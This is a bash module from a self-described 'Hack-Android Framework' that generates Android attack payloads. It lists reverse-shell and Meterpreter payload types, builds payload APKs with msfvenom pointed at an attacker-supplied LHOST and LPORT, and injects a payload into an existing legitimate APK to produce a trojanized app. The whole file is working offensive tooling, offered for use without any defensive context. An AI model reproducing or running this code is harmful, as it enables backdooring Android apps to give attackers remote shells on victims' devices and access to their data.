#!/bin/bash
################################################################################
# Hack-Android Framework - Payloads Module
#
# Module: payloads.sh
# Purpose: Generate and manage Android payloads
################################################################################

source modules/utils.sh

# ============================================================================
# PAYLOAD DEFINITIONS
# ============================================================================

declare -a AVAILABLE_PAYLOADS=(
    "android/shell/reverse_tcp:Reverse Shell (TCP)"
    "android/shell/reverse_http:Reverse Shell (HTTP)"
    "android/meterpreter/reverse_tcp:Meterpreter (TCP)"
    "android/meterpreter/reverse_http:Meterpreter (HTTP)"
    "android/meterpreter/reverse_https:Meterpreter (HTTPS)"
)

# ============================================================================
# PAYLOAD SELECTION
# ============================================================================

list_payloads() {
    echo ""
    echo -e "${CYAN}Available Payloads:${RESET}"
    echo ""
    for i in "${!AVAILABLE_PAYLOADS[@]}"; do
        local payload="${AVAILABLE_PAYLOADS[$i]}"
        local name="${payload#*:}"
        local type="${payload%:*}"
        printf "  %2d) %-40s (%s)\n" "$((i+1))" "$name" "$type"
    done
    echo ""
}

select_payload() {
    list_payloads
    read -p "Select payload [1-${#AVAILABLE_PAYLOADS[@]}]: " -r selection

    if [[ $selection =~ ^[0-9]+$ ]] && (( selection >= 1 && selection <= ${#AVAILABLE_PAYLOADS[@]} )); then
        local full="${AVAILABLE_PAYLOADS[$((selection-1))]}"
        SELECTED_PAYLOAD="${full%:*}"
        success "Selected: $SELECTED_PAYLOAD"
        return 0
    else
        error "Invalid selection"
        return 1
    fi
}

# ============================================================================
# PAYLOAD GENERATION
# ============================================================================

generate_apk_payload() {
    local lhost=$1
    local lport=$2
    local output=$3

    # Validate inputs
    validate_ip "$lhost" || return 1
    validate_port "$lport" || return 1
    [ -z "$output" ] && { error "Output file not specified"; return 1; }

    info "Generating payload APK..."
    info "  Payload: $SELECTED_PAYLOAD"
    info "  LHOST: $lhost"
    info "  LPORT: $lport"
    info "  Output: $output"

    # Generate with msfvenom
    if msfvenom -p "$SELECTED_PAYLOAD" \
        LHOST="$lhost" \
        LPORT="$lport" \
        -a dalvik \
        --platform android \
        -o "$output" 2>&1 | tee -a "$LOG_FILE"; then

        if [ -f "$output" ]; then
            success "Payload generated: $output"
            info "File size: $(du -h "$output" | cut -f1)"
            return 0
        fi
    fi

    error "Failed to generate payload"
    return 1
}

embed_payload_in_apk() {
    local original_apk=$1
    local lhost=$2
    local lport=$3
    local output=$4

    # Validate inputs
    validate_apk "$original_apk" || return 1
    validate_ip "$lhost" || return 1
    validate_port "$lport" || return 1
    [ -z "$output" ] && { error "Output file not specified"; return 1; }

    info "Embedding payload in original APK..."
    info "  Original APK: $original_apk"
    info "  Output: $output"

    if msfvenom -x "$original_apk" \
        -p "$SELECTED_PAYLOAD" \
        LHOST="$lhost" \
        LPORT="$lport" \
        -a dalvik \
        --platform android \
        -o "$output" 2>&1 | tee -a "$LOG_FILE"; then

        if [ -f "$output" ]; then
            success "Payload embedded: $output"
            info "File size: $(du -h "$output" | cut -f1)"
            return 0
        fi
    fi

    error "Failed to embed payload"
    return 1
}

# ============================================================================
# PAYLOAD INFO
# ============================================================================

get_payload_info() {
    local apk=$1

    validate_apk "$apk" || return 1

    info "APK Information:"

    # Try to extract package name
    if command -v aapt &> /dev/null; then
        local package=$(aapt dump badging "$apk" 2>/dev/null | grep "package:" | grep -oP "name='\K[^']+")
        [ -n "$package" ] && info "  Package: $package"
    elif command -v aapt2 &> /dev/null; then
        info "  (Use aapt2 for more info)"
    fi

    info "  File size: $(du -h "$apk" | cut -f1)"
    info "  MD5: $(md5sum "$apk" | cut -d' ' -f1)"
}

# ============================================================================
# EXPORTS
# ============================================================================

export -f list_payloads select_payload generate_apk_payload
export -f embed_payload_in_apk get_payload_info
